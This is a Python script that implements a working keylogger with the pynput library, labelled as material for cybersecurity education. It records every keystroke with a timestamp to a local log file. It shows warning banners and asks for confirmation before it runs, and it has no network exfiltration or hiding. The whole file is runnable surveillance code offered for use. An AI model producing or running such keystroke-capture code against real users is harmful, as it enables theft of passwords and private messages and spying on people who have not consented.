#!/usr/bin/env python3

"""
Keylogger for Cybersecurity Education

This program demonstrates a basic keylogger implementation for educational purposes.
It captures keystrokes and logs them to a file with timestamps.

WARNING: Using keyloggers without explicit permission is illegal and unethical.
This code is provided ONLY for educational purposes in a controlled environment.
"""

from pynput import keyboard
from datetime import datetime
import os
import sys
import time

# Configuration
LOG_FILE = "keylog.txt"  # File to save the keystrokes
TIME_FORMAT = "%Y-%m-%d %H:%M:%S"  # Format for timestamps


class Keylogger:
    """Basic keylogger implementation that records keystrokes with timestamps."""
    
    def __init__(self, log_file):
        """Initialize the keylogger with the specified log file."""
        self.log_file = log_file
        self.start_time = datetime.now()
        
        # Create log file directory if it doesn't exist
        log_dir = os.path.dirname(os.path.abspath(log_file))
        if not os.path.exists(log_dir):
            os.makedirs(log_dir)
            
        # Print banner
        self._print_banner()
    
    def _print_banner(self):
        """Display information banner when the keylogger starts."""
        print("\n" + "=" * 50)
        print("KEYLOGGER STARTED - FOR EDUCATIONAL PURPOSES ONLY")
        print(f"Recording keystrokes to: {self.log_file}")
        print(f"Started at: {self.start_time.strftime(TIME_FORMAT)}")
        print("Press Ctrl+C to stop the keylogger")
        print("=" * 50 + "\n")
    
    def _on_key_press(self, key):
        """Callback function that's called when a key is pressed."""
        try:
            # Get the current timestamp
            timestamp = datetime.now().strftime(TIME_FORMAT)
            
            # Format the key
            if hasattr(key, 'char'):
                # For normal characters
                key_char = key.char
            else:
                # For special keys like space, enter, etc.
                key_char = f"[{key}]"
            
            # Create log entry
            log_entry = f"[{timestamp}] {key_char}"
            
            # Write to file
            with open(self.log_file, 'a') as f:
                f.write(log_entry + "\n")
                
        except Exception as e:
            # In case of any error, write to file
            with open(self.log_file, 'a') as f:
                f.write(f"[ERROR] {str(e)}\n")
    
    def start(self):
        """Start the keylogger."""
        # Create a listener that will call our callback function when keys are pressed
        with keyboard.Listener(on_press=self._on_key_press) as listener:
            try:
                # Keep the main thread alive until the listener stops
                listener.join()
            except KeyboardInterrupt:
                # Handle Ctrl+C to stop the keylogger gracefully
                print("\nKeylogger stopped by user.")
                print(f"Log file saved at: {os.path.abspath(self.log_file)}")
                sys.exit(0)


def main():
    """Main function to run the keylogger."""
    # Create and start the keylogger
    keylogger = Keylogger(LOG_FILE)
    keylogger.start()


if __name__ == "__main__":
    # Display warning
    print("WARNING: This keylogger is for EDUCATIONAL PURPOSES ONLY.")
    print("Using keyloggers without explicit permission is illegal and unethical.")
    print("Continue only if you're using this in a controlled environment.")
    print("\nPress Enter to continue or Ctrl+C to exit...")
    
    try:
        input()
        main()
    except KeyboardInterrupt:
        print("\nExiting...")
        sys.exit(0)